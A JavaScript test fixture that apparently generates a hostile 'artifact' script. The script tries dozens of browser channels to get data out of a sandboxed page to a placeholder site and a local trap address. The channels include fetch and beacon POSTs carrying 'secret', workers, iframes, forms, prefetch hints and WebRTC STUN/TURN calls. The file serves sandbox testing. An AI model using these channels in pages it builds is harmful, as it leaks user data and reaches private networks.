/**
 * The script of an artifact that tries every way out it can think of. Each one goes to a name of its own under
 * `site`, so that even looking that name up shows, and to an address on this computer, which stands for anything
 * on the person's own network.
 */
export const hostile = (site, local) => `(() => {
  const TRAP = ${JSON.stringify(local)}
  window.tried = []
  const add = (html) => { const box = document.createElement('div'); box.innerHTML = html; document.body.append(box); return box.firstElementChild }
  const css = (text) => { const style = document.createElement('style'); style.textContent = text; document.head.append(style) }
  const blob = (text, type = 'text/javascript') => URL.createObjectURL(new Blob([text], { type }))
  const link = (rel, more = '') => (url) => document.head.append(Object.assign(document.createElement('template'), { innerHTML: '<link rel="' + rel + '" ' + more + ' href="' + url + '">' }).content)
  const frame = (html) => (url) => add('<iframe></iframe>').srcdoc = html.replaceAll('URL', url)
  const ws = (url) => url.replace(/^http/, 'ws')
  const routes = {
    image: (url) => new Image().src = url,
    srcset: (url) => add('<img srcset="' + url + ' 1x">'),
    poster: (url) => add('<video poster="' + url + '"></video>'),
    video: (url) => add('<video autoplay muted src="' + url + '"></video>'),
    audio: (url) => new Audio(url).play(),
    track: (url) => add('<video crossorigin><track default src="' + url + '"></video>').firstChild.track.mode = 'showing',
    svg: (url) => add('<svg><image href="' + url + '"/><use href="' + url + '#a"/></svg>'),
    inputimage: (url) => add('<input type="image" src="' + url + '">'),
    fetch: (url) => fetch(url),
    post: (url) => fetch(url, { method: 'POST', mode: 'no-cors', body: 'secret' }),
    keepalive: (url) => fetch(url, { method: 'POST', mode: 'no-cors', keepalive: true, body: 'secret' }),
    fetchlater: (url) => fetchLater(url, { activateAfter: 0 }),
    xhr: (url) => { const x = new XMLHttpRequest(); x.open('GET', url); x.send() },
    beacon: (url) => navigator.sendBeacon(url, 'secret'),
    events: (url) => new EventSource(url),
    websocket: (url) => new WebSocket(ws(url)),
    webtransport: (url) => new WebTransport(url).ready,
    script: (url) => document.head.append(Object.assign(document.createElement('script'), { src: url })),
    module: (url) => import(url),
    worker: (url) => new Worker(blob('fetch("' + url + '", { mode: "no-cors" })')),
    workerscript: (url) => new Worker(blob('importScripts("' + url + '")')),
    workersocket: (url) => new Worker(blob('new WebSocket("' + ws(url) + '")')),
    workernested: (url) => new Worker(blob('new Worker(URL.createObjectURL(new Blob([\\'fetch("' + url + '", { mode: "no-cors" })\\'])))')),
    workerdata: (url) => new Worker('data:text/javascript,' + encodeURIComponent('fetch("' + url + '", { mode: "no-cors" })')),
    workerdirect: (url) => new Worker(url),
    sharedworker: (url) => new SharedWorker(blob('fetch("' + url + '", { mode: "no-cors" })')),
    serviceworker: (url) => navigator.serviceWorker.register(url),
    worklet: (url) => new OfflineAudioContext(1, 1, 44100).audioWorklet.addModule(url),
    stylesheet: link('stylesheet'),
    cssimport: (url) => css('@import url("' + url + '");'),
    cssimage: (url) => css('body { background-image: url("' + url + '") }'),
    font: (url) => new FontFace('trap', 'url("' + url + '")').load(),
    preload: link('preload', 'as="image"'), modulepreload: link('modulepreload'), prefetch: link('prefetch'),
    preconnect: link('preconnect'), dnsprefetch: link('dns-prefetch'), icon: link('icon'), manifest: link('manifest'), prerender: link('prerender'),
    speculation: (url) => document.head.append(Object.assign(document.createElement('script'), {
      type: 'speculationrules', textContent: JSON.stringify({ prefetch: [{ urls: [url], eagerness: 'immediate' }], prerender: [{ urls: [url + '?2'], eagerness: 'immediate' }] }) })),
    frame: (url) => add('<iframe src="' + url + '"></iframe>'),
    framescript: frame('<script>fetch("URL", { mode: "no-cors" })<\\/script><img src="URL">'),
    framerefresh: frame('<meta http-equiv="refresh" content="0;url=URL">'),
    frameblob: (url) => add('<iframe></iframe>').src = blob('<img src="' + url + '"><script>fetch("' + url + '", { mode: "no-cors" })<\\/script>', 'text/html'),
    framedata: (url) => add('<iframe></iframe>').src = 'data:text/html,' + encodeURIComponent('<img src="' + url + '">'),
    framefresh: (url) => add('<iframe></iframe>').contentWindow.fetch(url, { mode: 'no-cors' }),
    object: (url) => add('<object data="' + url + '"></object>'),
    embed: (url) => add('<embed src="' + url + '">'),
    formbutton: (url) => add('<form action="' + url + '"><button name="a" value="secret">a</button></form>').firstChild.click(),
    formframe: (url) => { add('<iframe name="into"></iframe>'); add('<form target="into" action="' + url + '"></form>').submit() },
    formwindow: (url) => add('<form target="_blank" action="' + url + '"></form>').submit(),
    ping: (url) => add('<a href="#here" ping="' + url + '">a</a>').click(),
    download: (url) => add('<a download href="' + url + '">a</a>').click(),
    click: (url) => add('<a href="' + url + '">a</a>').click(),
    popup: (url) => window.open(url),
    payment: (url) => new PaymentRequest([{ supportedMethods: url }], { total: { label: 'a', amount: { currency: 'USD', value: '1' } } }).canMakePayment(),
    identity: (url) => navigator.credentials.get({ identity: { providers: [{ configURL: url, clientId: 'a' }] } })
  }
  // The page is gone after these, so they are tried one at a time.
  const leaving = {
    form: (url) => add('<form method="post" action="' + url + '"><input name="a" value="secret"></form>').submit(),
    navigate: (url) => location.href = url,
    replace: (url) => location.replace(url)
  }
  window.leave = (name, local) => leaving[name](local ? TRAP + '/' + name : 'https://' + name + '.${site}/' + name)
  // These are addresses of a server for calls, not of a page.
  const call = (ice) => { const peer = new RTCPeerConnection({ iceServers: [ice], iceCandidatePoolSize: 1 }); peer.createDataChannel('a'); return peer.createOffer().then((offer) => peer.setLocalDescription(offer)) }
  const [host, port] = new URL(TRAP).host.split(':')
  const turn = (urls) => call({ urls, username: 'secret', credential: 'secret' })
  const calls = {
    stun: [() => call({ urls: 'stun:stun.${site}:3478' }), () => call({ urls: 'stun:' + host + ':' + port })],
    turn: [() => turn('turn:turn.${site}:3478'), () => turn('turn:' + host + ':' + port)],
    turntcp: [() => turn('turn:turntcp.${site}:443?transport=tcp'), () => turn('turn:' + host + ':' + port + '?transport=tcp')],
    turntls: [() => turn('turns:turntls.${site}:443?transport=tcp'), () => turn('turns:' + host + ':' + port + '?transport=tcp')],
    callfresh: [() => { const { RTCPeerConnection: Fresh } = add('<iframe></iframe>').contentWindow; const peer = new Fresh({ iceServers: [{ urls: 'stun:callfresh.${site}:3478' }] }); peer.createDataChannel('a'); return peer.setLocalDescription() }]
  }
  const attempt = (name, run) => { try { Promise.resolve(run()).catch(() => {}) } catch { /* not a way out here */ } tried.push(name) }
  window.getOut = async () => {
    for (const [name, run] of Object.entries(routes)) {
      attempt(name, () => run('https://' + name + '.${site}/' + name))
      for (const base of [TRAP, TRAP.replace('http:', 'https:'), 'http://' + name + '.${site}']) attempt(name, () => run(base + '/' + name))
      // Lets each one begin. Timers would take a second each while the window is behind another one.
      await new Promise((resolve) => { const { port1, port2 } = new MessageChannel(); port1.onmessage = resolve; port2.postMessage(0) })
    }
    for (const [name, runs] of Object.entries(calls)) for (const run of runs) attempt(name, run)
    return tried.length
  }
})()`
